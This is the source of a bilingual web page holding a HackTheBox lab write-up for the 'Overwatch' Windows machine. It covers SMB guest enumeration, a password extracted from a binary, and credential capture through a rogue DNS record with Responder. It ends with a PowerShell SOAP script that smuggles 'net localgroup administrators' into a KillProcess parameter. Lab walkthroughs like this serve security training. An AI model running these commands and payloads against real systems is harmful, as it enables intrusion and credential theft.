import { Terminal, Key, Database, Shield, Network } from "lucide-react";
import { PageHeader } from "@/components/PageHeader";

import { T } from "@/components/T";
function CodeBlock({
  children,
  title,
  result,
}: {
  children: string;
  title?: React.ReactNode;
  result?: boolean;
}) {
  const label = result ? <T fr="Résultat" en="Output" /> : title;
  return (
    <div className="my-4">
      {label && (
        <p className={`mb-1 text-xs font-mono ${result ? "text-primary" : "text-muted-foreground"}`}>
          {label}
        </p>
      )}
      <pre className="overflow-x-auto rounded-lg border border-border bg-card p-4 font-mono text-sm text-muted-foreground">
        <code className="whitespace-pre">{children}</code>
      </pre>
    </div>
  );
}

export const metadata = {
  title: "Overwatch | Writeup HTB | 0xbbuddha",
  description: "Writeup de la machine Overwatch (HackTheBox, Medium, Windows) – SMB, MSSQL, DNS, WinRM, PowerShell injection.",
};

export default function WriteupOverwatchPage() {
  return (
    <div className="mx-auto max-w-4xl px-4 py-8 sm:px-6 lg:px-10 lg:py-10">
      <PageHeader
        eyebrow="Writeup"
        title="Overwatch"
        description={<T fr="Machine Windows Server 2022 Active Directory. Accès initial via SMB guest, extraction de credentials depuis un binaire, puis élévation via injection PowerShell dans un service SOAP." en="Windows Server 2022 Active Directory machine. Initial access through SMB guest, credentials pulled out of a binary, then escalation through PowerShell injection in a SOAP service." />}
        breadcrumbs={[
          { label: "README", href: "/" },
          { label: "Writeups", href: "/writeups" },
          { label: "Overwatch" },
        ]}
        stats={[
          { label: <T fr="Plateforme" en="Platform" />, value: "HackTheBox" },
          { label: <T fr="Difficulté" en="Difficulty" />, value: "Medium" },
          { label: "Date", value: "2026-02-17" },
        ]}
        logo={{ src: "/htb-overwatch.png", alt: "Overwatch HTB machine avatar" }}
      />

      <article className="mt-8 space-y-10">

        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<>
            <Terminal className="size-5 text-primary" />
            1. Reconnaissance
          </>} en={<><Terminal className="size-5 text-primary" /> 1. Reconnaissance</>} /></h2>
          <p className="text-muted-foreground"><T fr={<>
            Scan Nmap révèle un domaine Active Directory <strong>overwatch.htb</strong>, machine <strong>S200401</strong>. Ports ouverts : DNS (53), Kerberos (88), LDAP (389, 636, 3268), SMB (445), RDP (3389), WinRM (5985), et un port MSSQL non standard (6520).
          </>} en={<>An Nmap scan shows an Active Directory domain <strong>overwatch.htb</strong>, host <strong>S200401</strong>. Open ports: DNS (53), Kerberos (88), LDAP (389, 636, 3268), SMB (445), RDP (3389), WinRM (5985), and MSSQL on a non-standard port (6520).</>} /></p>
          <CodeBlock title={<T fr="Commande" en="Command" />}>
{`nmap -Pn -sV -p- 10.129.1.48 -T5`}
          </CodeBlock>
          <CodeBlock title={<T fr="Résultat" en="Output" />} result>
{`PORT     STATE SERVICE       VERSION
53/tcp   open  domain        Simple DNS Plus
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: overwatch.htb)
445/tcp  open  microsoft-ds?
3389/tcp open  ms-wbt-server Microsoft Terminal Services
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0
6520/tcp open  ms-sql-s      Microsoft SQL Server 2022`}
          </CodeBlock>
        </section>

        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<>
            <Database className="size-5 text-primary" />
            2. Accès SMB (guest)
          </>} en={<><Database className="size-5 text-primary" /> 2. SMB access (guest)</>} /></h2>
          <p className="text-muted-foreground"><T fr={<>
            Authentification <strong>guest</strong> sans mot de passe fonctionne. Énumération des partages et des RID du domaine.
          </>} en={<><strong>Guest</strong> authentication with no password works. Enumerating shares and domain RIDs.</>} /></p>
          <CodeBlock title={<T fr="Commande" en="Command" />}>
{`nxc smb overwatch.htb -u 'guest' -p '' --shares`}
          </CodeBlock>
          <CodeBlock title={<T fr="Résultat" en="Output" />} result>
{`SMB  10.129.5.218  445  S200401  [+] overwatch.htb\\guest:
Share           Permissions     Remark
-----           -----------     ------
ADMIN$                          Remote Admin
C$                              Default share
IPC$            READ            Remote IPC
NETLOGON                        Logon server share
software$       READ            
SYSVOL                          Logon server share`}
          </CodeBlock>
          <p className="text-muted-foreground"><T fr={<>
            Partage <strong>software$</strong> en lecture. Énumération RID pour lister utilisateurs et groupes du domaine.
          </>} en={<><strong>software$</strong> share readable. RID enumeration to list the domain&apos;s users and groups.</>} /></p>
          <CodeBlock title={<T fr="Commande" en="Command" />}>
{`nxc smb overwatch.htb -u 'guest' -p '' --rid-brute`}
          </CodeBlock>
          <p className="text-muted-foreground"><T fr={<>
            Nombreux utilisateurs (Charlie.Moss, Tracy.Burns, etc.) et groupes, notamment <strong>sqlsvc</strong> (RID 1104) et <strong>sqlmgmt</strong> (1105).
          </>} en={<>Lots of users (Charlie.Moss, Tracy.Burns, etc.) and groups, including <strong>sqlsvc</strong> (RID 1104) and <strong>sqlmgmt</strong> (1105).</>} /></p>
        </section>

        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<>
            <Key className="size-5 text-primary" />
            3. Extraction de credentials (overwatch.exe)
          </>} en={<><Key className="size-5 text-primary" /> 3. Extracting credentials (overwatch.exe)</>} /></h2>
          <p className="text-muted-foreground"><T fr={<>
            Téléchargement du contenu du partage <strong>software$</strong> via smbclient. Le dossier <code className="rounded bg-muted px-1">Monitoring</code> contient <strong>overwatch.exe</strong> et des DLLs.
          </>} en={<>Downloading the <strong>software$</strong> share with smbclient. The <code className="rounded bg-muted px-1">Monitoring</code> folder holds <strong>overwatch.exe</strong> and some DLLs.</>} /></p>
          <CodeBlock title={<T fr="Commande" en="Command" />}>
{`smbclient //overwatch.htb/software\\$ -U 'guest%'
smb: \\> recurse ON
smb: \\> prompt OFF
smb: \\> mget *`}
          </CodeBlock>
          <p className="text-muted-foreground"><T fr={<>
            Analyse du binaire avec <code className="rounded bg-muted px-1">strings</code> pour chercher des mots de passe en clair.
          </>} en={<>Running <code className="rounded bg-muted px-1">strings</code> on the binary to look for cleartext passwords.</>} /></p>
          <CodeBlock title={<T fr="Commande" en="Command" />}>
{`strings -el overwatch.exe | grep -i "pass"`}
          </CodeBlock>
          <CodeBlock title={<T fr="Résultat" en="Output" />} result>
{`Server=localhost;Database=SecurityLogs;User Id=sqlsvc;Password=TI0LKcfHzZw1Vv;`}
          </CodeBlock>
          <p className="text-muted-foreground"><T fr={<>
            Chaîne de connexion MSSQL trouvée : <strong>sqlsvc / TI0LKcfHzZw1Vv</strong>.
          </>} en={<>MSSQL connection string found: <strong>sqlsvc / TI0LKcfHzZw1Vv</strong>.</>} /></p>
        </section>

        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<>
            <Database className="size-5 text-primary" />
            4. Accès MSSQL (sqlsvc)
          </>} en={<><Database className="size-5 text-primary" /> 4. MSSQL access (sqlsvc)</>} /></h2>
          <p className="text-muted-foreground"><T fr={<>
            Connexion à MSSQL sur le port <strong>6520</strong> avec les identifiants extraits.
          </>} en={<>Connecting to MSSQL on port <strong>6520</strong> with the extracted credentials.</>} /></p>
          <CodeBlock title={<T fr="Commande" en="Command" />}>
{`nxc smb overwatch.htb -u 'sqlsvc' -p 'TI0LKcfHzZw1Vv'`}
          </CodeBlock>
          <CodeBlock title={<T fr="Résultat" en="Output" />} result>
{`SMB  10.129.5.218  445  S200401  [+] overwatch.htb\\sqlsvc:TI0LKcfHzZw1Vv`}
          </CodeBlock>
          <CodeBlock title="Connexion MSSQL (port 6520)">
{`mssqlclient.py sqlsvc:'TI0LKcfHzZw1Vv'@10.129.1.48 -port 6520 -windows-auth`}
          </CodeBlock>
          <CodeBlock title={<T fr="Résultat" en="Output" />} result>
{`[*] Encryption required, switching to TLS
[*] INFO(S200401\\SQLEXPRESS): Changed database context to 'master'.
SQL (OVERWATCH\\sqlsvc  guest@master)>`}
          </CodeBlock>
        </section>

        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<>
            <Network className="size-5 text-primary" />
            5. Capture NTLM via linked server
          </>} en={<><Network className="size-5 text-primary" /> 5. NTLM capture through a linked server</>} /></h2>
          <p className="text-muted-foreground"><T fr={<>
            Tentative de capture NTLM via <strong>xp_dirtree</strong> vers notre serveur SMB. La première tentative avec le compte machine <strong>S200401$</strong> ne donne rien d’exploitable. On utilise <strong>bloodyAD</strong> pour ajouter un enregistrement DNS pointant vers notre IP, puis on configure un linked server vers ce nom.
          </>} en={<>Trying an NTLM capture with <strong>xp_dirtree</strong> to our SMB server. The first attempt, with the machine account <strong>S200401$</strong>, gives nothing usable. We use <strong>bloodyAD</strong> to add a DNS record pointing to our IP, then set up a linked server to that name.</>} /></p>
          <CodeBlock title="Commande (ajout DNS record)">
{`bloodyAD --host 10.129.1.48 --domain overwatch.htb -u sqlsvc -p 'TI0LKcfHzZw1Vv' add dnsRecord SQL07 10.10.16.23`}
          </CodeBlock>
          <CodeBlock title={<T fr="Résultat" en="Output" />} result>
{`[+] SQL07 has been successfully added`}
          </CodeBlock>
          <p className="text-muted-foreground"><T fr={<>
            Lancement de Responder avec <code className="rounded bg-muted px-1">-wFdv</code> pour capturer les requêtes MSSQL. Depuis MSSQL, exécution d’une requête vers le linked server <strong>SQL07</strong>.
          </>} en={<>Starting Responder with <code className="rounded bg-muted px-1">-wFdv</code> to catch MSSQL requests. From MSSQL, running a query against the linked server <strong>SQL07</strong>.</>} /></p>
          <CodeBlock title="Depuis mssqlclient">
{`EXEC ('SELECT 1') AT SQL07;`}
          </CodeBlock>
          <CodeBlock title={<T fr="Résultat (Responder)" en="Output (Responder)" />}>
{`[MSSQL] Received connection from 10.129.1.48
[MSSQL] Cleartext Client   : 10.129.1.48
[MSSQL] Cleartext Hostname : SQL07 ()
[MSSQL] Cleartext Username : sqlmgmt
[MSSQL] Cleartext Password : bIhBbzMMnB82yx`}
          </CodeBlock>
          <p className="text-muted-foreground"><T fr={<>
            Credentials MSSQL capturés en clair : <strong>sqlmgmt / bIhBbzMMnB82yx</strong>.
          </>} en={<>MSSQL credentials captured in cleartext: <strong>sqlmgmt / bIhBbzMMnB82yx</strong>.</>} /></p>
        </section>

        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<>
            <Shield className="size-5 text-primary" />
            6. Accès WinRM (sqlmgmt)
          </>} en={<><Shield className="size-5 text-primary" /> 6. WinRM access (sqlmgmt)</>} /></h2>
          <p className="text-muted-foreground"><T fr={<>
            Connexion WinRM avec <strong>sqlmgmt</strong>.
          </>} en={<>WinRM login as <strong>sqlmgmt</strong>.</>} /></p>
          <CodeBlock title={<T fr="Commande" en="Command" />}>
{`nxc winrm 10.129.1.48 -u sqlmgmt -p 'bIhBbzMMnB82yx'`}
          </CodeBlock>
          <CodeBlock title={<T fr="Résultat" en="Output" />} result>
{`WINRM  10.129.1.48  5985  S200401  [+] overwatch.htb\\sqlmgmt:bIhBbzMMnB82yx (Pwn3d!)`}
          </CodeBlock>
          <CodeBlock title="Connexion WinRM (evil-winrm)">
{`evil-winrm-py -i 10.129.1.48 -u sqlmgmt -p 'bIhBbzMMnB82yx'`}
          </CodeBlock>
          <CodeBlock title="Lecture user.txt">
{`cat ../Desktop/user.txt`}
          </CodeBlock>
          <CodeBlock title={<T fr="Résultat (user.txt)" en="Output (user.txt)" />} result>
{`REDACTED`}
          </CodeBlock>
        </section>

        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<>
            <Shield className="size-5 text-primary" />
            7. Élévation de privilèges – Injection PowerShell
          </>} en={<><Shield className="size-5 text-primary" /> 7. Privilege escalation: PowerShell injection</>} /></h2>
          <p className="text-muted-foreground"><T fr={<>
            Découverte d’un service SOAP <strong>MonitoringService</strong> sur le port <strong>8000</strong> (écoute locale). Analyse du WSDL révèle une méthode <strong>KillProcess</strong> qui prend un nom de processus en paramètre.
          </>} en={<>We find a SOAP service <strong>MonitoringService</strong> on port <strong>8000</strong> (listening locally). Its WSDL shows a <strong>KillProcess</strong> method that takes a process name as a parameter.</>} /></p>
          <CodeBlock title={<T fr="Commande" en="Command" />}>
{`netstat -ano | findstr 8000`}
          </CodeBlock>
          <CodeBlock title={<T fr="Résultat" en="Output" />} result>
{`TCP    0.0.0.0:8000           0.0.0.0:0              LISTENING       4`}
          </CodeBlock>
          <CodeBlock title={<T fr="Récupération WSDL" en="Fetching the WSDL" />}>
{`curl "http://localhost:8000/MonitorService?wsdl" -UseBasicParsing`}
          </CodeBlock>
          <p className="text-muted-foreground"><T fr={<>
            Le service expose <strong>KillProcess(processName)</strong>. Si le serveur utilise directement le paramètre dans une commande PowerShell (ex. <code className="rounded bg-muted px-1">Stop-Process -Name $processName</code>), on peut injecter du code via le séparateur <code className="rounded bg-muted px-1">;</code>.
          </>} en={<>The service exposes <strong>KillProcess(processName)</strong>. If the server drops the parameter straight into a PowerShell command (e.g. <code className="rounded bg-muted px-1">Stop-Process -Name $processName</code>), we can inject code with the <code className="rounded bg-muted px-1">;</code> separator.</>} /></p>
          <CodeBlock title={<T fr="Script PowerShell d'exploitation" en="PowerShell exploit script" />}>
{`$Url = "http://localhost:8000/MonitorService"
$Action = "http://tempuri.org/IMonitoringService/KillProcess"
$Payload = "notepad; net localgroup administrators sqlmgmt /add"
$Body = @"
<s:Envelope xmlns:s="http://schemas.xmlsoap.org/soap/envelope/">
    <s:Body>
        <KillProcess xmlns="http://tempuri.org/">
            <processName>$Payload</processName>
        </KillProcess>
    </s:Body>
</s:Envelope>
"@
Invoke-WebRequest -Uri $Url -Method Post -ContentType "text/xml; charset=utf-8" -Body $Body -Headers @{"SOAPAction" = $Action}`}
          </CodeBlock>
          <p className="text-muted-foreground"><T fr={<>
            Le payload injecte <code className="rounded bg-muted px-1">net localgroup administrators sqlmgmt /add</code> pour ajouter sqlmgmt au groupe Administrators. Vérification puis reconnexion WinRM pour accéder au Desktop de l’Administrator.
          </>} en={<>The payload injects <code className="rounded bg-muted px-1">net localgroup administrators sqlmgmt /add</code> to add sqlmgmt to the Administrators group. Check, then log back in over WinRM to reach the Administrator&apos;s Desktop.</>} /></p>
          <CodeBlock title={<T fr="Vérification" en="Check" />}>
{`net localgroup administrators | select-string "sqlmgmt"`}
          </CodeBlock>
          <CodeBlock title="Lecture root.txt">
{`type C:\\Users\\Administrator\\Desktop\\root.txt`}
          </CodeBlock>
          <CodeBlock title={<T fr="Résultat (root.txt)" en="Output (root.txt)" />} result>
{`REDACTED`}
          </CodeBlock>
        </section>

        <section className="rounded-lg border border-border bg-card p-6">
          <h3 className="font-mono font-semibold text-primary"><T fr={<>Récap</>} en={<>Recap</>} /></h3>
          <ul className="mt-2 list-inside list-disc space-y-1 text-sm text-muted-foreground">
            <li><T fr={<>Recon : AD overwatch.htb, SMB guest, partage software$</>} en={<>Recon: AD overwatch.htb, SMB guest, software$ share</>} /></li>
            <li><T fr={<>Extraction : strings sur overwatch.exe → sqlsvc / TI0LKcfHzZw1Vv</>} en={<>Extraction: strings on overwatch.exe → sqlsvc / TI0LKcfHzZw1Vv</>} /></li>
            <li><T fr={<>MSSQL : connexion sur port 6520 avec sqlsvc</>} en={<>MSSQL: login on port 6520 as sqlsvc</>} /></li>
            <li><T fr={<>DNS : bloodyAD pour ajouter SQL07 → notre IP</>} en={<>DNS: bloodyAD to add SQL07 → our IP</>} /></li>
            <li><T fr={<>Capture : linked server MSSQL vers SQL07 → credentials sqlmgmt en clair</>} en={<>Capture: MSSQL linked server to SQL07 → sqlmgmt credentials in cleartext</>} /></li>
            <li><T fr={<>WinRM : connexion avec sqlmgmt → user.txt</>} en={<>WinRM: login as sqlmgmt → user.txt</>} /></li>
            <li><T fr={<>Privesc : injection PowerShell dans MonitoringService (KillProcess) → ajout à Administrators</>} en={<>Privesc: PowerShell injection in MonitoringService (KillProcess) → added to Administrators</>} /></li>
            <li><T fr={<>Flags : root.txt via Administrator</>} en={<>Flags: root.txt as Administrator</>} /></li>
          </ul>
        </section>
      </article>
    </div>
  );
}
